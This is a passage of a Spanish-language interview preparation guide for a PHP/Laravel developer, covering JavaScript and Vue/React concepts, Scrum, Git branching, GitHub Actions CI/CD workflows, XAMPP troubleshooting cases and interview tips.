## 11. Frontend: JavaScript, jQuery/Ajax, Vue, React

**131. ¿Diferencia entre `var`, `let` y `const`?**
🗣️ `var` es una nota pegada en toda la oficina; `let`/`const` solo valen dentro de su sala (bloque).
🔧 `var`: scope de función + hoisting. `let`/`const`: scope de bloque; `const` impide reasignar (un objeto/array `const` sí puede mutar). Preferir `const`, luego `let`.
💡
```js
for (var i = 0; i < 3; i++) setTimeout(() => console.log(i)); // 3 3 3
for (let j = 0; j < 3; j++) setTimeout(() => console.log(j)); // 0 1 2
```

**132. ¿Qué son closures, hoisting y `this`?**
🗣️ Closure: una función que "se lleva una mochila" con las variables del lugar donde nació.
🔧 Closure: la función recuerda su scope. Hoisting: declaraciones se elevan. `this` depende de *cómo se llama* la función; las arrow functions heredan `this` del contexto.
💡
```js
function contador() { let n = 0; return () => ++n; }
const c = contador(); c(); c(); // 2
```

**133. ¿Qué son Promises y `async/await`?**
🗣️ Una promesa es un "ticket de pedido": no tienes el plato aún, pero te avisan cuando esté listo o si hubo problemas.
🔧 Estados: pending/fulfilled/rejected. `async/await` es sintaxis más legible con `try/catch`. `Promise.all` ejecuta en paralelo (falla si una falla; `allSettled` espera todas).
💡
```js
const [u, p] = await Promise.all([fetch('/api/user'), fetch('/api/pedidos')]);
```

**134. ¿Qué es el event loop?**
🗣️ Un cocinero con un solo par de manos: deja la masa reposando (tarea asíncrona) y atiende otro pedido, volviendo cuando está lista.
🔧 JS es monohilo. Call stack, Web APIs, cola de microtareas (promises) y de macrotareas (`setTimeout`); las microtareas se procesan antes. Bloquear el hilo con un bucle largo congela la UI.
💡 `setTimeout(fn, 0)` corre *después* del código síncrono actual.

**135. ¿Qué es AJAX y cómo se hace con jQuery y `fetch`?**
🗣️ Es pedir datos al servidor "por detrás" y actualizar una parte de la página, sin recargarla (como el chat que se actualiza solo).
🔧 Peticiones asíncronas. `fetch` no rechaza en errores HTTP (404/500): debes revisar `r.ok`. Enviar CSRF en POST (Laravel) y manejar errores/loading.
💡
```js
// jQuery
$.ajax({ url: '/api/users', method: 'POST', data: JSON.stringify(d),
  contentType: 'application/json', headers: {'X-CSRF-TOKEN': token} })
  .done(r => console.log(r)).fail(xhr => console.error(xhr.status));

// fetch
const r = await fetch('/api/users', { method: 'POST',
  headers: {'Content-Type': 'application/json'}, body: JSON.stringify(d) });
if (!r.ok) throw new Error(r.status);
const data = await r.json();
```

**136. ¿Qué es CORS y cómo se soluciona?**
🗣️ El guardia de un edificio solo deja entrar peticiones de dominios que el servidor haya autorizado.
🔧 El navegador bloquea peticiones entre orígenes (esquema+dominio+puerto) distintos salvo que el servidor responda con `Access-Control-Allow-Origin` (y el preflight `OPTIONS` lo apruebe). Se resuelve **en el servidor**: Laravel `config/cors.php`. No se arregla desde el front; `*` con credenciales es inseguro.
💡 Front en `localhost:5173` y API en `localhost:8000` → son orígenes distintos → CORS.

**137. ¿Qué es la delegación de eventos en jQuery?**
🗣️ En vez de contratar un recepcionista por cada habitación, hay uno en el pasillo que atiende a todas, incluidas las habitaciones que se construyan después.
🔧 `$(document).on('click', '.btn', fn)` escucha en un ancestro y funciona con elementos creados dinámicamente.
💡 `$('.btn').click(...)` no funciona en botones agregados después por Ajax.

**138. ¿Cómo funciona la reactividad en Vue 3? `ref` vs `reactive`.**
🗣️ Una hoja de Excel: cambias una celda y las fórmulas que dependen de ella se recalculan solas.
🔧 Basada en Proxies. `ref` envuelve cualquier valor (acceso con `.value` en script); `reactive` para objetos. `computed` = valor derivado y cacheado; `watch` = efectos secundarios ante cambios.
💡
```js
const cantidad = ref(2), precio = ref(1000);
const total = computed(() => cantidad.value * precio.value);
```

**139. ¿Options API vs Composition API? Props, emits y v-model.**
🗣️ Options API: archivador por tipo de documento. Composition: carpetas por tema, con todo lo relacionado junto.
🔧 Options organiza por opciones (`data`, `methods`); Composition (`<script setup>`) agrupa por funcionalidad y permite composables reutilizables. Props: datos padre→hijo (solo lectura). Emits: eventos hijo→padre. `v-model`: enlace bidireccional.
💡 `<InputBusqueda v-model="texto" />` y `defineEmits(['update:modelValue'])`.

**140. ¿Vue vs React? ¿`v-if` vs `v-show`?**
🗣️ Vue: viene con más cosas "de fábrica"; React: más libertad y piezas a elección.
🔧 Vue: plantillas HTML, reactividad automática. React: JSX, flujo unidireccional, hooks (`useState`, `useEffect`); re-renderiza al cambiar estado. `v-if` crea/destruye el DOM; `v-show` solo alterna `display` (mejor si se alterna con frecuencia). Estado global: Pinia/Vuex vs Redux/Context. Pruebas: Vue Test Utils/Jest/Testing Library.
💡 `key` en `v-for`/listas React: ayuda a identificar cada elemento y evita bugs al reordenar.

---

## 12. Scrum

**141. ¿Qué es Scrum?**
🗣️ Es una forma de trabajar en equipo entregando valor en "ciclos cortos": en vez de construir una casa entera y mostrarla al final, entregas habitación por habitación y le preguntas al cliente si le gusta.
🔧 Framework ágil con ciclos de 1–4 semanas (sprints), equipo autoorganizado y entregas incrementales. Roles: Product Owner, Scrum Master, Developers. Eventos: Sprint Planning, Daily, Review, Retrospective. Artefactos: Product Backlog, Sprint Backlog, Incremento.
💡 Sprint de 2 semanas: al final hay algo funcionando que el cliente puede ver.

**142. ¿Cuáles son los roles de Scrum?**
🗣️ PO = "dueño del restaurante" que decide el menú; Scrum Master = "capitán" que quita obstáculos; Devs = cocineros que preparan los platos.
🔧 **Product Owner:** maneja y prioriza el backlog, representa al negocio. **Scrum Master:** facilita el proceso, protege al equipo de interrupciones. **Developers:** (incluye QA, diseño) construyen el incremento y se autoorganizan.
💡 El Scrum Master no es "el jefe": no asigna tareas.

**143. ¿Qué es la Daily Scrum y qué se dice?**
🗣️ Una reunión de pie de 15 minutos, como la de un equipo deportivo antes de seguir el partido: ¿vamos bien? ¿hay algo que nos frene?
🔧 Máx. 15 min, mismo lugar/hora. Se revisa el avance hacia el Sprint Goal. Formato clásico: qué hice, qué haré, qué impedimentos tengo. No es reporte al jefe ni discusión técnica larga (eso se hace después, "parking lot").
💡 "Ayer terminé la validación del formulario; hoy hago los tests; estoy bloqueado porque la API de pagos de staging no responde".

**144. ¿Qué es Sprint Planning?**
🗣️ Reunión para decidir qué comprometemos para las próximas 2 semanas, según nuestra capacidad.
🔧 Responde: *¿qué podemos entregar?* (se elige del backlog, se define el Sprint Goal) y *¿cómo lo haremos?* (se dividen historias en tareas). Se considera velocidad histórica y disponibilidad.
💡 Si el equipo suele completar 25 puntos, no se planifican 50.

**145. ¿Qué son Sprint Review y Retrospectiva? ¿Diferencia?**
🗣️ Review: mostrar al cliente lo que construimos. Retro: el equipo, entre sí, conversa sobre cómo trabajó y qué mejorar.
🔧 Review: demo del incremento a stakeholders y obtener feedback (adapta el backlog). Retrospectiva: inspección del proceso (qué salió bien, qué mal, acciones concretas). Formatos: Start/Stop/Continue, 4Ls.
💡 Retro: "los PRs tardan 3 días en revisarse" → acción: revisar PRs antes del mediodía.

**146. ¿Qué es el Product Backlog y qué son las historias de usuario?**
🗣️ El backlog es la "lista de deseos priorizada" del producto; una historia describe una necesidad desde el punto de vista del usuario.
🔧 Formato: "Como [rol] quiero [acción] para [beneficio]" + criterios de aceptación (idealmente Given/When/Then). Deben cumplir INVEST (independiente, negociable, valiosa, estimable, pequeña, testeable).
💡 "Como cliente quiero recuperar mi contraseña por correo para volver a entrar sin llamar a soporte".

**147. ¿Cómo se manejan las tareas durante el sprint?**
🗣️ Con un tablero de "pendiente / en curso / hecho" que todos ven: como una pizarra de cocina con pedidos.
🔧 Tablero Kanban en Jira/Azure Boards/GitHub Projects: To Do → In Progress → In Review → Testing → Done. Historias divididas en tareas (backend, front, tests). Límite de trabajo en curso (WIP) para no abrir muchas cosas a la vez. Cada tarea enlazada a su rama/PR.
💡 Si un ticket lleva 4 días en "In Review", se levanta en la daily.

**148. ¿Qué es la Definition of Done (DoD)?**
🗣️ El criterio común para decir "terminado": no vale "me funciona a mí".
🔧 Lista acordada por el equipo: código revisado (PR aprobado), tests pasan, sin errores de linter, documentación actualizada, desplegado en staging, criterios de aceptación validados.
💡 Sin DoD, "terminado" significa cosas distintas para cada persona y se acumula deuda.

**149. ¿Qué son story points y la velocidad?**
🗣️ Medir el "tamaño" relativo de una tarea (S, M, L) en vez de las horas, porque estimar horas exactas suele fallar.
🔧 Puntos (Fibonacci: 1, 2, 3, 5, 8) miden esfuerzo, complejidad e incertidumbre relativa. Velocidad = puntos completados por sprint; sirve para pronosticar, no para presionar ni comparar equipos. Técnica: Planning Poker.
💡 Si una historia es de 13 puntos, se divide: es demasiado incierta.

**150. ¿Qué haces si a mitad de sprint llega un cambio urgente o hay un bloqueo?**
🗣️ Se habla rápido y claro: o se cambia algo del sprint por lo urgente, o el cambio espera al siguiente sprint.
🔧 Se comunica al PO/Scrum Master; si es realmente urgente, se negocia qué sale del sprint (el alcance cambia, no la calidad ni la fecha). Bloqueos: levantar en la daily o antes; no esperar en silencio. Los bugs críticos de producción se tratan como excepción.
💡 "Si metemos el hotfix de facturación, la historia de reportes pasa al próximo sprint. ¿Les parece?".

---

## 13. Git y estrategias de ramas

**151. ¿Qué es Git y por qué usarlo?**
🗣️ Es el "historial de cambios" de Word llevado a código: puedes volver a cualquier versión, ver quién cambió qué y trabajar en paralelo sin pisarte.
🔧 Sistema de control de versiones distribuido: cada dev tiene el historial completo. Conceptos: commit, rama, merge, remoto (`origin`). GitHub/GitLab/Azure Repos añaden colaboración (PRs, issues).
💡 Si un cambio rompe producción, `git revert` lo deshace de forma segura.

**152. ¿Qué es una rama (branch) y para qué sirve?**
🗣️ Una copia paralela de trabajo: pruebas una idea sin tocar la versión principal, como un borrador.
🔧 Un puntero ligero a un commit. Permite desarrollar funcionalidades/bugs aislados y luego fusionarlos. Crear: `git switch -c feature/login`.
💡 `main` se mantiene estable; el trabajo diario ocurre en ramas.

**153. ¿Diferencia entre `git fetch`, `git pull` y `git clone`?**
🗣️ `clone` = descargar todo el proyecto por primera vez. `fetch` = "ver qué hay de nuevo" sin tocar tu trabajo. `pull` = traerlo *y* mezclarlo.
🔧 `pull` = `fetch` + `merge` (o `rebase` con `--rebase`). Usa `fetch` para inspeccionar antes de integrar.
💡 `git fetch && git log HEAD..origin/main` muestra qué cambios llegan.

**154. ¿Qué diferencia hay entre `merge` y `rebase`?**
🗣️ Merge: unir dos caminos dejando constancia del cruce. Rebase: "reescribir" tu camino para que parezca que partió desde el punto más nuevo.
🔧 Merge crea un *merge commit* y conserva la historia real. Rebase reaplica tus commits encima de otra base y deja historia lineal, pero **reescribe commits** (nuevos hashes): no hacerlo en ramas compartidas. Squash agrupa commits en uno.
💡
```bash
git switch feature/x
git fetch origin && git rebase origin/main   # actualizar mi rama antes del PR
```

**155. ¿Qué es un conflicto de merge y cómo lo resuelves?**
🗣️ Dos personas editaron la misma frase del mismo documento: Git no sabe cuál versión conservar y te pide que decidas.
🔧 Git marca los bloques `<<<<<<<`, `=======`, `>>>>>>>`. Editas el archivo, eliges/combinas, `git add`, y continúas (`git merge --continue` / `git rebase --continue`). Después ejecuta tests. Hablar con el autor del otro cambio si hay dudas.
💡 Evitar conflictos grandes: ramas cortas, integrar `main` seguido y PRs pequeños.

**156. ¿Qué es Git Flow?**
🗣️ Un "reglamento de tránsito" con carriles fijos para desarrollo, versiones y emergencias.
🔧 Ramas: `main` (producción), `develop` (integración), `feature/*`, `release/*`, `hotfix/*`. Adecuado para versiones planificadas, pero más pesado y con ramas de vida larga.
💡 Software empaquetado con versiones numeradas (v2.3) suele usar Git Flow.

**157. ¿Qué es GitHub Flow y Trunk-Based Development?**
🗣️ GitHub Flow: una sola vía principal y ramas cortas. Trunk-based: todos integran a la principal muy a menudo, en cambios mínimos.
🔧 GitHub Flow: `main` siempre desplegable; rama → PR → revisión + CI → merge → deploy. Trunk-based: ramas de horas/1–2 días, *feature flags* para ocultar lo incompleto. Ideal para CI/CD y despliegues frecuentes.
💡 Una web con despliegues diarios encaja en GitHub Flow.

**158. ¿Qué convención de nombres de ramas y commits usas?**
🗣️ Ponerles etiquetas claras para que cualquiera entienda de qué trata.
🔧 Ramas: `feature/ABC-123-login`, `bugfix/…`, `hotfix/…`, `release/1.4.0` (con ID del ticket). Commits en imperativo y claros; *Conventional Commits*: `feat:`, `fix:`, `docs:`, `refactor:`, `test:`, `chore:`.
💡 Mal: "cambios". Bien: `fix(pagos): evita doble cobro al reintentar webhook`.

**159. ¿Qué es un Pull Request y cómo debe ser un buen PR?**
🗣️ Es pedir "revisen mi trabajo antes de incorporarlo": un segundo par de ojos que mejora la calidad.
🔧 Pequeño y enfocado; descripción con qué/por qué/cómo probar; enlace al ticket; CI en verde; sin código no relacionado. Revisor: legibilidad, bugs, seguridad, pruebas. Usar `CODEOWNERS`, plantilla de PR y *branch protection* (revisión obligatoria).
💡 Un PR de 5000 líneas no se revisa bien; uno de 200, sí.

**160. ¿Qué diferencia hay entre `git reset`, `git revert` y `git checkout/restore`?**
🗣️ `revert`: un "cambio inverso" que deja constancia. `reset`: "como si nunca hubiera pasado" (borra historia). `restore`: descartar cambios locales de un archivo.
🔧 `revert <hash>` crea un nuevo commit que deshace (seguro en ramas compartidas). `reset --soft/--mixed/--hard` mueve la rama (`--hard` descarta cambios, peligroso). `git restore archivo` descarta cambios sin commitear.
💡 Si ya hiciste push a `main` y debes deshacer, usa `revert`, no `reset` + `push --force`.

**161. ¿Qué es `git stash` y cuándo lo usas?**
🗣️ Dejar tu trabajo a medias en un cajón para atender algo urgente y recuperarlo después.
🔧 `git stash push -m "wip login"`, `git stash list`, `git stash pop`. Útil al cambiar de rama sin commitear.
💡 Estás a medias en una feature y llega un bug urgente: `stash` → rama hotfix → vuelves y `pop`.

**162. ¿Qué es `cherry-pick`?**
🗣️ Tomar solo *un* cambio puntual de otra rama, como sacar una sola fruta del canasto.
🔧 `git cherry-pick <hash>` aplica ese commit en la rama actual. Útil para llevar un hotfix a una rama de release. Si se abusa, genera commits duplicados y confusión.
💡 Corriges un bug en `main` y lo necesitas en `release/1.3`: `git cherry-pick abc123`.

**163. ¿Cómo manejas un hotfix en producción?**
🗣️ Un arreglo de emergencia por un camino rápido, sin esperar el ciclo normal, pero sin saltarse la seguridad.
🔧 Rama desde `main`/tag en producción (`hotfix/…`) → arreglo mínimo + test → PR con revisión rápida → merge → deploy → etiquetar versión (`v1.4.1`) → asegurar que el arreglo llegue también a `develop`/ramas activas.
💡 Error crítico en cálculo de IVA: se corrige en 1 hora con el mismo proceso, no copiando archivos al servidor.

**164. ¿Qué es el versionado semántico (SemVer) y los tags?**
🗣️ Un sistema de numeración que avisa cuán importante es el cambio: arreglo menor, función nueva o cambio que rompe cosas.
🔧 `MAJOR.MINOR.PATCH`: MAJOR rompe compatibilidad, MINOR agrega funciones compatibles, PATCH corrige bugs. Los *tags* marcan versiones: `git tag -a v1.4.0 -m "..."` y `git push --tags`. Los *releases* de GitHub se basan en ellos.
💡 1.4.2 → 1.5.0 (nueva función) → 2.0.0 (cambio incompatible en la API).

**165. ¿Qué es `.gitignore` y qué nunca debe subirse?**
🗣️ La lista de cosas que no se guardan en el álbum: basura o cosas privadas.
🔧 Excluir `vendor/`, `node_modules/`, `.env`, logs, `storage/*.key`, builds, archivos del IDE. Nunca subir secretos: aunque lo borres después, queda en el historial (hay que rotar la clave; herramientas: `git filter-repo`, secret scanning). Se versionan `composer.lock` y `package-lock.json`.
💡 Un `.env` subido por error expone credenciales de BD a quien tenga acceso al repositorio.

---

## 14. CI/CD con GitHub Actions

**166. ¿Qué es CI/CD?**
🗣️ Una línea de ensamblaje automática: cada vez que alguien aporta un cambio, un robot lo revisa, lo prueba y (si todo sale bien) lo entrega.
🔧 **CI** (Integración Continua): en cada push/PR se compila, ejecutan linters y tests. **CD**: *Delivery* (siempre listo para desplegar, con aprobación manual) o *Deployment* (despliega automático). Beneficios: detecta errores temprano, reduce errores humanos, entregas más frecuentes.
💡 Un PR con un test roto no se puede fusionar: el robot lo bloquea.

**167. ¿Qué es GitHub Actions y cuáles son sus componentes?**
🗣️ El "robot" integrado en GitHub, programado con una receta en un archivo.
🔧 **Workflow** (YAML en `.github/workflows/`), **event/trigger** (`push`, `pull_request`, `schedule`, `workflow_dispatch`), **job** (conjunto de pasos en un runner), **step** (comando o *action*), **runner** (máquina que ejecuta, hosted o self-hosted), **action** (pieza reutilizable, p. ej. `actions/checkout`).
💡 Un push dispara el workflow `ci.yml`, que corre el job `test` en `ubuntu-latest`.

**168. Escribe un workflow de CI para un proyecto Laravel.**
🗣️ Es la receta: descarga el código, prepara PHP, instala dependencias y corre las pruebas.
🔧
```yaml
name: CI
on:
  pull_request:
  push:
    branches: [main]
jobs:
  test:
    runs-on: ubuntu-latest
    services:
      postgres:
        image: postgres:16
        env: { POSTGRES_PASSWORD: secret, POSTGRES_DB: testing }
        ports: ['5432:5432']
        options: >-
          --health-cmd "pg_isready" --health-interval 10s --health-retries 5
    steps:
      - uses: actions/checkout@v4
      - uses: shivammathur/setup-php@v2
        with: { php-version: '8.3', extensions: pdo_pgsql, coverage: pcov }
      - uses: actions/cache@v4
        with:
          path: vendor
          key: composer-${{ hashFiles('composer.lock') }}
      - run: composer install --prefer-dist --no-progress
      - run: cp .env.example .env && php artisan key:generate
      - run: vendor/bin/pint --test
      - run: php artisan test
        env: { DB_CONNECTION: pgsql, DB_HOST: 127.0.0.1, DB_DATABASE: testing, DB_USERNAME: postgres, DB_PASSWORD: secret }
```
💡 El `services` levanta una BD temporal para las pruebas de integración.

**169. ¿Cómo manejas secretos y variables en GitHub Actions?**
🗣️ Es una caja fuerte donde guardas las claves; el robot las usa pero nadie las ve.
🔧 *Settings → Secrets and variables → Actions* (`secrets.X`), o secretos por *Environment* (staging/production) con aprobaciones. Se usan como `${{ secrets.SSH_KEY }}`; GitHub los enmascara en logs. Mejor: OIDC con la nube (sin claves de larga vida). Nunca imprimir secretos con `echo`; ojo con PRs de forks.
💡 `environment: production` + *required reviewers* = el deploy espera aprobación manual.

**170. ¿Cómo despliegas a una VM por SSH con GitHub Actions?**
🗣️ El robot entra por la puerta con su propia llave y ejecuta los pasos de la instalación.
🔧
```yaml
deploy:
  needs: test
  if: github.ref == 'refs/heads/main'
  runs-on: ubuntu-latest
  environment: production
  steps:
    - uses: appleboy/ssh-action@v1
      with:
        host: ${{ secrets.HOST }}
        username: deploy
        key: ${{ secrets.SSH_KEY }}
        script: |
          cd /var/www/app
          git pull origin main
          composer install --no-dev -o
          php artisan migrate --force
          php artisan config:cache route:cache view:cache
          php artisan queue:restart
```
💡 `needs: test` asegura que no se despliegue si los tests fallan.

**171. ¿Qué son los artefactos y el caché en Actions?**
🗣️ Artefactos: los "resultados" que quieres guardar (reportes). Caché: las "herramientas ya descargadas" para no bajarlas de nuevo cada vez.
🔧 `actions/upload-artifact` guarda archivos (reporte ZAP/JMeter, cobertura). `actions/cache` (o `cache: composer`/`npm` en setup actions) acelera instalando dependencias; la clave se basa en el hash del lock.
💡 Cache de `vendor` reduce el pipeline de 4 a 1 minuto.

**172. ¿Cómo ejecutas pruebas en matriz (matrix)?**
🗣️ Probar el mismo producto en varios "escenarios" a la vez, como probar un auto en asfalto, lluvia y nieve.
🔧 `strategy.matrix` ejecuta el job con varias combinaciones (versión de PHP/Node, SO, BD).
💡
```yaml
strategy:
  matrix:
    php: ['8.2', '8.3']
steps:
  - uses: shivammathur/setup-php@v2
    with: { php-version: '${{ matrix.php }}' }
```

**173. ¿Cómo agregas pruebas de frontend y calidad al pipeline?**
🗣️ Que el robot también revise la parte visual y el estilo del código.
🔧 Job con `actions/setup-node`, `npm ci`, `npm run lint`, `npm test` (Jest/Vitest), `npm run build`. E2E con Cypress/Playwright (acciones oficiales). Seguridad: `composer audit`, `npm audit`, CodeQL, Dependabot, SonarQube.
💡 Un PR que rompe el build del front se detecta antes de que llegue a staging.

**174. ¿Qué haces si un pipeline falla?**
🗣️ Como cuando la alarma suena: primero ver qué la activó antes de apagarla.
🔧 Abrir el log del step fallido; reproducir localmente; distinguir entre fallo real, test inestable (*flaky*) o problema de entorno (dependencia, secreto faltante, límite de tiempo); re-ejecutar solo si es transitorio; corregir causa raíz. Habilitar debug con `ACTIONS_STEP_DEBUG` si hace falta.
💡 "Funciona en mi máquina" pero falla en CI → versión de PHP/extensión distinta; fijar versiones en el workflow.

**175. ¿Qué estrategias de despliegue conoces y cómo haces rollback?**
🗣️ Es cambiar las instalaciones de un local abierto sin que los clientes lo noten, y poder volver atrás si algo sale mal.
🔧 *Recreate* (con downtime), *Rolling* (instancia por instancia), *Blue/Green* (dos entornos y se cambia el tráfico), *Canary* (a un % de usuarios). Rollback: volver al release/tag anterior (symlink `current` a `releases/anterior`, `git revert`, re-ejecutar el workflow con el tag previo). Las migraciones de BD deben ser compatibles hacia atrás.
💡 Conservar las últimas 5 releases en el servidor permite rollback en segundos.

---

## 15. Casos hipotéticos con XAMPP (troubleshooting)

> Método general: **1) leer el mensaje exacto, 2) revisar logs, 3) cambiar una sola cosa a la vez, 4) verificar.** Logs en XAMPP: `xampp/apache/logs/error.log`, `xampp/mysql/data/*.err`, `xampp/php/logs/php_error_log`, y `storage/logs/laravel.log`.

### Caso 1: Apache no inicia ("Port 80 in use by...")

**Situación:** Abres el panel de XAMPP, presionas *Start* en Apache y se pone en rojo: *"Port 80 in use by 'System'"* o *"Apache shutdown unexpectedly"*.

🗣️ **En simple:** Es como querer estacionar en un espacio que ya ocupa otro auto. Hay que averiguar quién está ahí, o estacionar en otro lado.

🔧 **Diagnóstico y solución:**
1. Identificar quién usa el puerto: `netstat -ano | findstr :80` → anotar el PID → `tasklist | findstr <PID>`.
2. Culpables típicos: IIS / World Wide Web Publishing Service, Skype, VMware, otro Apache/Nginx o *SQL Server Reporting Services*.
3. Opción A: detener el servicio (`services.msc` → IIS → Detener/Deshabilitar).
4. Opción B: cambiar el puerto de Apache: en `httpd.conf` `Listen 8080` y `ServerName localhost:8080`; en `extra/httpd-ssl.conf` cambiar `Listen 443` → `4433` (si el 443 también falla).
5. Reiniciar Apache y entrar a `http://localhost:8080`.

💡 **Ejemplo:** El PID 4 es "System": normalmente es `http.sys` de IIS. Se resuelve deteniendo *World Wide Web Publishing Service*. Si cambias el puerto, recuerda actualizar `APP_URL` y las URLs de tu proyecto.

### Caso 2: MySQL se detiene solo

**Situación:** MySQL arranca y se apaga: *"MySQL shutdown unexpectedly"*. phpMyAdmin no conecta.

🗣️ **En simple:** Como un archivador cuyo cajón se atascó tras un corte de luz: el mecanismo no puede abrirse y hay que repararlo con cuidado sin perder papeles.

🔧 **Diagnóstico y solución:**
1. Revisar `xampp/mysql/data/<equipo>.err`.
2. Si es puerto 3306 ocupado (otro MySQL instalado): detener ese servicio o cambiar `port=3307` en `my.ini` (y en `.env` `DB_PORT`).
3. Si es corrupción InnoDB tras apagado brusco: **primero copiar** `mysql/data` a un respaldo. Luego, en `my.ini`, `innodb_force_recovery = 1` (subir hasta 4 si es necesario) → arrancar → exportar las BD con `mysqldump` → quitar la opción → reinstalar datos limpios.
4. Alternativa: restaurar `mysql/backup` sobre `mysql/data` (conservando las carpetas de tus BD y `ibdata1`).

💡 **Ejemplo:** El error *"Table 'mysql.plugin' doesn't exist"* indica que el diccionario del sistema está dañado; la copia en `mysql/backup` lo repara. Lección: respalda con `mysqldump` periódicamente y apaga XAMPP con *Stop*, no con el botón de la PC.

### Caso 3: Laravel muestra 404/403 salvo en la página principal

**Situación:** `http://localhost/miapp/public` carga, pero `/login` da *404 Not Found*; o todo da *403 Forbidden*.

🗣️ **En simple:** Es como un edificio con recepción: el recepcionista (`index.php`) debe recibir a todos, pero Apache no tiene la instrucción de dirigirlos a él.

🔧 **Diagnóstico y solución:**
1. Verificar que `mod_rewrite` está habilitado en `httpd.conf`: `LoadModule rewrite_module modules/mod_rewrite.so` (sin `#`).
2. En el `<Directory "C:/xampp/htdocs">` poner `AllowOverride All` para que lea `.htaccess`.
3. Comprobar que existe `public/.htaccess`.
4. Mejor práctica: VirtualHost con `DocumentRoot "C:/xampp/htdocs/miapp/public"`, en `extra/httpd-vhosts.conf`, y `127.0.0.1 miapp.test` en el archivo hosts (editar como administrador). 403 → `Require all granted`.
5. Reiniciar Apache.

💡 **Ejemplo:**
```apache
<VirtualHost *:80>
    ServerName miapp.test
    DocumentRoot "C:/xampp/htdocs/miapp/public"
    <Directory "C:/xampp/htdocs/miapp/public">
        AllowOverride All
        Require all granted
    </Directory>
</VirtualHost>
```
Así también evitas exponer `.env` y el código fuera de `public/`.

### Caso 4: "Your PHP version does not satisfy requirement" / falta extensión

**Situación:** Al ejecutar `composer install` o `php artisan`, aparece *"requires php ^8.2"* o *"ext-pdo_pgsql is missing"*; o la web falla pero la consola funciona (o viceversa).

🗣️ **En simple:** Tienes dos cajas de herramientas y usas la equivocada, o a la correcta le falta una llave.

🔧 **Diagnóstico y solución:**
1. `php -v` y `where php`: ¿es el PHP de XAMPP (`C:\xampp\php`) o hay otro en el PATH? Ajustar el PATH para que XAMPP sea el primero.
2. `php --ini` indica qué `php.ini` usa la consola; Apache puede usar otro (ver con `phpinfo()`).
3. Habilitar extensiones en `php.ini` quitando `;`: `extension=pdo_pgsql`, `pgsql`, `zip`, `gd`, `intl`, `mbstring`, `fileinfo`.
4. Subir `memory_limit`, `upload_max_filesize`, `post_max_size` si es necesario.
5. Reiniciar Apache. Verificar con `php -m | findstr pgsql`.
6. Si la versión de XAMPP es antigua: instalar un XAMPP con la versión de PHP que pide el proyecto.

💡 **Ejemplo:** Composer da *"ext-zip is missing"*: en `php.ini` se habilita `extension=zip`; sin ella, Composer cae a descargas lentas por `git` o falla.

### Caso 5: Pantalla 500 o error de conexión a la BD tras clonar el proyecto

**Situación:** Clonas el repo de un compañero y, al abrirlo, ves *"500 Server Error"*, *"No application encryption key"* o *"SQLSTATE[HY000] [2002] Connection refused"*.

🗣️ **En simple:** El repositorio trae el "mueble" pero no las "llaves ni la dirección de la casa": esos datos son locales y secretos y por eso no se versionan.

🔧 **Diagnóstico y solución:**
1. `copy .env.example .env`.
2. `composer install` (crea `vendor/`).
3. `php artisan key:generate`.
4. Configurar BD en `.env`: `DB_HOST=127.0.0.1` (a veces `localhost` falla según el socket), `DB_PORT`, `DB_DATABASE` (crearla antes en phpMyAdmin), `DB_USERNAME=root`, `DB_PASSWORD=` (vacío por defecto en XAMPP).
5. `php artisan config:clear` y `cache:clear` (la configuración puede estar cacheada).
6. `php artisan migrate --seed`.
7. Permisos y carpeta `storage/logs/laravel.log` para ver el error exacto; `APP_DEBUG=true` solo en local.
8. Si phpMyAdmin dice *"Access denied"*: la contraseña de root se cambió; ajustar `xampp/phpMyAdmin/config.inc.php`.

💡 **Ejemplo:** `Connection refused` + MySQL apagado en el panel XAMPP = solo faltaba iniciar MySQL. Dato clave: tras `config:cache`, `env()` fuera de `config/` devuelve `null`, por lo que cambios en `.env` "no hacen efecto" hasta `config:clear`.

---

## 16. Consejos para la entrevista

1. **Responde con estructura:** definición simple → cómo funciona → ejemplo real de tu experiencia. Si puedes explicarlo a alguien no técnico, lo entiendes.
2. **Cuenta casos reales:** "Una vez un 502 resultó ser el socket de PHP-FPM tras una actualización". Los ejemplos concretos valen más que las definiciones.
3. **Sé honesto con lo que no sabes:** "No lo he usado en producción, pero entiendo que funciona así… y lo investigaría con…". Mostrar método de resolución puntúa.
4. **Seguridad y calidad se mencionan solos:** consultas preparadas, validación, tests, revisión de código, secretos fuera del repo.
5. **Prepara 3 historias propias:** un bug difícil que resolviste, un conflicto en el equipo/proceso, y algo que aprendiste.
6. **Practica comandos clave de memoria:** `git rebase`, `systemctl`, `ss -tulpn`, `php artisan`, `EXPLAIN`, `dig`.
7. **Haz preguntas al final:** ¿cómo es su flujo de ramas/CI? ¿cómo son los despliegues? ¿tienen QA/code review? Demuestra criterio de semi senior.
8. **Revisa el perfil del cargo:** énfasis en PHP/Laravel, Vue/React, JS, PostgreSQL, Git, Scrum y QA; lo "deseable" (TypeScript, Cypress/Playwright, JMeter/K6, ZAP, GitHub Actions) suma si lo mencionas con ejemplos.

¡Mucho éxito! 🍀
